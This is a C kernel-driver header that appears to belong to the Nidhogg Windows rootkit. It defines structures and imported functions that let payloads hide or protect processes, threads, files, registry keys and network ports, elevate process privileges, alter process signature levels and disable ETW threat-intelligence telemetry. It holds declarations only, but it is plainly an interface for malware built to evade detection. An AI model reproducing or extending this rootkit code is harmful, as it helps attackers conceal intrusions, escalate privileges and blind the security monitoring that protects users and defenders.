#pragma once
#include <ntddk.h>

#define NIDHOGG_NOF_API_VERSION 1UL
#ifdef NIDHOGG_NOF_PAYLOAD
#define NIDHOGG_NOF_IMPORT __declspec(dllimport)
#else
#define NIDHOGG_NOF_IMPORT
#endif

#ifdef __cplusplus
extern "C" {
#endif

typedef struct _NofApiHeader { ULONG Size; ULONG Version; } NofApiHeader;
typedef struct _NofApiProcessState { NofApiHeader Header; ULONG Pid; UCHAR Enabled; } NofApiProcessState;
typedef struct _NofApiProcessId { NofApiHeader Header; ULONG Pid; } NofApiProcessId;
typedef struct _NofApiProcessSignature {
	NofApiHeader Header; ULONG Pid; UCHAR SignerType; UCHAR SignatureSigner;
} NofApiProcessSignature;
typedef struct _NofApiTypeRequest { NofApiHeader Header; ULONG Type; } NofApiTypeRequest;
typedef struct _NofApiThreadState { NofApiHeader Header; ULONG Tid; UCHAR Enabled; } NofApiThreadState;
typedef struct _NofApiFileState { NofApiHeader Header; WCHAR Path[260]; UCHAR Enabled; } NofApiFileState;
typedef struct _NofApiRegistryItem {
	NofApiHeader Header; ULONG Type; WCHAR KeyPath[255]; WCHAR ValueName[260];
} NofApiRegistryItem;
typedef struct _NofApiBooleanRequest { NofApiHeader Header; UCHAR Enabled; } NofApiBooleanRequest;
typedef struct _NofApiPortState {
	NofApiHeader Header; ULONG Type; USHORT Port; UCHAR Remote; UCHAR Enabled;
} NofApiPortState;

NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ProtectUnprotectProcess(const NofApiProcessState* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ClearProcesses(const NofApiTypeRequest* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$HideUnhideProcess(const NofApiProcessState* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ElevateProcess(const NofApiProcessId* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$SetProcessSignatureLevel(const NofApiProcessSignature* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ProtectUnprotectThread(const NofApiThreadState* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ClearThreads(const NofApiTypeRequest* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$HideUnhideThread(const NofApiThreadState* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ProtectUnprotectFile(const NofApiFileState* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ClearProtectedFiles(const NofApiTypeRequest* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ProtectHideRegitem(const NofApiRegistryItem* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$UnprotectUnhideRegitem(const NofApiRegistryItem* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ClearRegitems(const NofApiTypeRequest* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$EnableDisableEtwti(const NofApiBooleanRequest* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$HideUnhidePort(const NofApiPortState* request);
NIDHOGG_NOF_IMPORT NTSTATUS nidhogg$ClearHiddenPorts(const NofApiTypeRequest* request);

#ifdef __cplusplus
}
#endif

#if !defined(NIDHOGG_NOF_PAYLOAD) && defined(__cplusplus)

_IRQL_requires_(PASSIVE_LEVEL)
NTSTATUS NofApiCallIoctl(_In_ PDEVICE_OBJECT device, _In_ ULONG code,
	_In_reads_bytes_opt_(inputLength) void* input, _In_ ULONG inputLength,
	_Out_writes_bytes_opt_(outputLength) void* output = nullptr,
	_In_ ULONG outputLength = 0);

_IRQL_requires_(PASSIVE_LEVEL)
PVOID ResolveNidhoggNofImport(_In_z_ const CHAR* functionName);
#endif
